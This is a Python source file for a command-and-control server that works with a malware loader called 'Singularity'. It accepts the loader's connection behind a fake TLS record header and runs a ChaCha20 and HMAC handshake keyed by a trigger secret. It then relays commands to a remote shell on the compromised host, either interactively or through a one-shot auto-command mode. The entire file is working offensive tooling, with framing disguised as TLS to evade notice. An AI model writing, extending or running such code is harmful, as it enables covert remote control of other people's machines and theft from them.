#!/usr/bin/env python3
"""c2_session.py — terminal C2 for the Singularity loader (stdlib only).

The loader sends a fake TLS record header, then a 16-byte client nonce.
This server replies with a 16-byte server nonce; both derive a 32-byte
session key with ChaCha20(secret, nonce=client_nonce[:12], ctr=1) over
(client_nonce||server_nonce). Everything after that is framed:

    u32be length | u32be counter | ChaCha20(payload) | HMAC-SHA256 tag (16B)

The tag is HMAC-SHA256(session_key, dir||ctr||ct) truncated to 16 bytes;
a bad tag or an unexpected counter aborts the session. After the key
exchange both sides confirm it: the client sends the encrypted frame
"NCH1" and the server answers with "NCH2".

Nonce per frame is [dir, ctr:4 big-endian, 0...]. From the loader's side
tx frames use dir 0 and rx frames dir 1, so the server mirrors that:
send=1, recv=0.

Usage:
  c2_session.py --listen 8443 --secret 'TRIGGER_SECRET'
  c2_session.py --listen 8443 --secret S --auto-cmd 'id -u'   # smoke test
  TRIGGER_SECRET=S c2_session.py --listen 8443               # preferred (no argv leak)
"""
import argparse
import os
import select
import hashlib
import hmac as hmac_mod
import time
import socket
import struct
import sys
import termios
import time

MASK = 0xFFFFFFFF


def rotl(v, n):
    return ((v << n) & MASK) | (v >> (32 - n))


def chacha_block(state):
    x = list(state)
    def qr(a, b, c, d):
        x[a] = (x[a] + x[b]) & MASK; x[d] = rotl(x[d] ^ x[a], 16)
        x[c] = (x[c] + x[d]) & MASK; x[b] = rotl(x[b] ^ x[c], 12)
        x[a] = (x[a] + x[b]) & MASK; x[d] = rotl(x[d] ^ x[a], 8)
        x[c] = (x[c] + x[d]) & MASK; x[b] = rotl(x[b] ^ x[c], 7)
    for _ in range(10):
        qr(0, 4, 8, 12); qr(1, 5, 9, 13); qr(2, 6, 10, 14); qr(3, 7, 11, 15)
        qr(0, 5, 10, 15); qr(1, 6, 11, 12); qr(2, 7, 8, 13); qr(3, 4, 9, 14)
    out = [(x[i] + state[i]) & MASK for i in range(16)]
    return struct.pack("<16I", *out)


def chacha20_xor(buf, key, nonce, counter):
    state = list(struct.unpack("<4I", b"expand 32-byte k")) + \
            list(struct.unpack("<8I", key)) + [counter] + \
            list(struct.unpack("<3I", nonce))
    out = bytearray()
    for off in range(0, len(buf), 64):
        ks = chacha_block(state)
        state[12] = (state[12] + 1) & MASK
        chunk = buf[off:off + 64]
        out += bytes(a ^ b for a, b in zip(chunk, ks[:len(chunk)]))
    return bytes(out)


def recv_exact(sock, n, deadline=None):
    buf = b""
    while len(buf) < n:
        if deadline is not None:
            left = deadline - time.monotonic()
            if left <= 0:
                raise socket.timeout("handshake deadline")
            sock.settimeout(left)
        c = sock.recv(n - len(buf))
        if not c:
            raise EOFError
        buf += c
    return buf


def frame_nonce(direction, ctr):
    return bytes([direction]) + struct.pack(">I", ctr) + b"\x00" * 7


def mac(key, direction, ctr, ct):
    """16-byte HMAC-SHA256 over dir || ctr || len || ciphertext."""
    msg = bytes([direction]) + struct.pack(">II", ctr, len(ct)) + ct
    return hmac_mod.new(key, msg, hashlib.sha256).digest()[:16]


class Session:
    def __init__(self, sock, key):
        self.sock = sock
        self.key = key
        self.tx = 0
        self.rx = 0

    def send(self, data):
        nonce = frame_nonce(1, self.tx)
        ct = chacha20_xor(data, self.key, nonce, 0)
        self.sock.sendall(struct.pack(">II", len(ct), self.tx) + ct +
                          mac(self.key, 1, self.tx, ct))
        self.tx += 1

    def recv(self, deadline=None):
        ln, ctr = struct.unpack(">II", recv_exact(self.sock, 8, deadline))
        if ln > 4096 or ctr != self.rx:
            raise EOFError
        ct = recv_exact(self.sock, ln, deadline)
        tag = recv_exact(self.sock, 16, deadline)
        if not hmac_mod.compare_digest(tag, mac(self.key, 0, ctr, ct)):
            raise EOFError          # wrong key or tampered frame
        self.rx += 1
        return chacha20_xor(ct, self.key, frame_nonce(0, ctr), 0)


def handshake(sock, secret, deadline=None):
    cn = recv_exact(sock, 16, deadline)
    sn = os.urandom(16)
    sock.sendall(sn)
    buf = cn + sn
    key = chacha20_xor(buf, secret, cn[:12], 1)[:32]
    sess = Session(sock, key)
    # Key confirmation: the client proves it derived the same key before any
    # command is decrypted into its PTY.
    if sess.recv(deadline) != b"NCH1":
        raise EOFError
    sess.send(b"NCH2")
    return sess


def relay(conn, sess, a):
    if a.auto_cmd:
        data = b""
        end = time.time() + a.timeout
        # A delayed command (e.g. `sleep 2; echo hi`) must not be truncated:
        # keep reading until the total budget or a sustained 6 s silence.
        # The socket has no timeout while a frame is being read — a timeout
        # mid-frame would discard the partial bytes and desynchronise the
        # stream (observed: `seq 1 4000` cut at 3993). Idleness is detected
        # with select() between frames instead.
        conn.settimeout(None)
        idle = 0.0
        try:
            sess.send(a.auto_cmd.encode() + b"\n")
            while time.time() < end:
                r, _, _ = select.select([conn], [], [], 2.0)
                if not r:
                    idle += 2.0
                    if data and idle >= 6.0:
                        break
                    continue
                data += sess.recv()
                idle = 0.0
        except (EOFError, OSError):
            # Peer closed / stream ended: still emit everything collected.
            pass
        sys.stdout.write(data.decode("utf-8", "replace"))
        return

    # interactive relay: stdin -> target, target -> stdout
    conn.settimeout(None)
    # stdin may be closed (systemd, `0<&-`): fileno() would raise ValueError
    # and tear down an established session with a bare traceback.
    try:
        stdin_fd = sys.stdin.fileno()
    except (AttributeError, ValueError, OSError):
        stdin_fd = None

    # Put a real terminal into raw-ish mode. Without this the local line
    # discipline keeps ECHO and ISIG on: typed commands are echoed twice
    # (local + remote PTY), input is line-buffered, and Ctrl-C sends SIGINT
    # to this relay process instead of the remote shell, killing the
    # session.  Keep OPOST so the target's output still formats normally.
    saved_tty = None
    if stdin_fd is not None:
        try:
            if os.isatty(stdin_fd):
                saved_tty = termios.tcgetattr(stdin_fd)
                raw = termios.tcgetattr(stdin_fd)
                raw[0] &= ~(termios.BRKINT | termios.ICRNL | termios.INPCK |
                            termios.ISTRIP | termios.IXON)
                raw[3] &= ~(termios.ECHO | termios.ICANON |
                            termios.IEXTEN | termios.ISIG)
                raw[6][termios.VMIN] = 1
                raw[6][termios.VTIME] = 0
                termios.tcsetattr(stdin_fd, termios.TCSADRAIN, raw)
        except (termios.error, OSError):
            saved_tty = None

    try:
        while True:
            watch = [conn] if stdin_fd is None else [conn, stdin_fd]
            r, _, _ = select.select(watch, [], [])
            if conn in r:
                data = sess.recv()
                while data:
                    data = data[os.write(1, data):]
            if stdin_fd is not None and stdin_fd in r:
                data = os.read(stdin_fd, 4096)
                if not data:
                    break
                sess.send(data)
    except (EOFError, KeyboardInterrupt, OSError):
        pass
    finally:
        if saved_tty is not None:
            try:
                termios.tcsetattr(stdin_fd, termios.TCSADRAIN, saved_tty)
            except (termios.error, OSError):
                pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--listen", type=int, default=8443)
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--secret", default=None,
                    help="prefer TRIGGER_SECRET env; this flag is visible in argv")
    ap.add_argument("--auto-cmd", default=None,
                    help="send this once, print output, exit (test mode)")
    ap.add_argument("--timeout", type=float, default=15.0)
    a = ap.parse_args()

    secret_str = a.secret or os.environ.get("TRIGGER_SECRET", "")
    if not secret_str:
        sys.exit("--secret or TRIGGER_SECRET required")
    if a.auto_cmd is not None and len(a.auto_cmd.encode()) + 1 > 4096:
        sys.exit("--auto-cmd must be <= 4095 bytes (frame cap, newline included)")
    if a.secret:
        print("[!] --secret is visible in argv; prefer TRIGGER_SECRET",
              file=sys.stderr)
    secret = (secret_str + "0" * 32).encode()[:32]

    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((a.bind, a.listen))
    srv.listen(16)

    # One thread per connection with a short absolute pre-auth budget: an
    # unauthenticated peer can no longer occupy the listener for the whole
    # handshake timeout (pre-auth DoS).
    import threading
    session_lock = threading.Lock()
    # Bound the number of concurrent pre-auth connections: one thread per
    # accept with no cap lets an unauthenticated peer exhaust the C2 host
    # with thousands of sockets even though each has a 3 s budget.
    conn_slots = threading.Semaphore(32)
    done = threading.Event()
    preauth = min(a.timeout, 3.0)

    def handle(conn, addr):
        try:
            _handle(conn, addr)
        finally:
            conn_slots.release()

    def _handle(conn, addr):
        conn.settimeout(preauth)
        conn.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
        for _opt, _val in (("TCP_KEEPIDLE", 10), ("TCP_KEEPINTVL", 5),
                           ("TCP_KEEPCNT", 3)):
            if hasattr(socket, _opt):
                conn.setsockopt(socket.IPPROTO_TCP, getattr(socket, _opt), _val)
        print("[+] connection from %s:%d" % addr, file=sys.stderr)
        deadline = time.monotonic() + preauth
        try:
            recv_exact(conn, 29, deadline)    # fake TLS record header
            sess = handshake(conn, secret, deadline)
        except (EOFError, OSError, socket.timeout) as e:
            print("[!] handshake failed: %s" % e, file=sys.stderr)
            conn.close()
            return
        if not session_lock.acquire(blocking=False):
            print("[!] session already active — rejecting duplicate",
                  file=sys.stderr)
            conn.close()
            return
        print("[+] session established", file=sys.stderr)
        try:
            relay(conn, sess, a)
        finally:
            session_lock.release()
            conn.close()
            done.set()

    srv.settimeout(0.5)
    total = time.monotonic() + a.timeout
    while True:
        try:
            conn, addr = srv.accept()
        except socket.timeout:
            if a.auto_cmd and (done.is_set() or time.monotonic() > total):
                break
            continue
        if not conn_slots.acquire(blocking=False):
            print("[!] connection cap reached — rejecting %s:%d" % addr,
                  file=sys.stderr)
            conn.close()
            continue
        threading.Thread(target=handle, args=(conn, addr), daemon=True).start()
        if a.auto_cmd and done.is_set():
            break
    srv.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
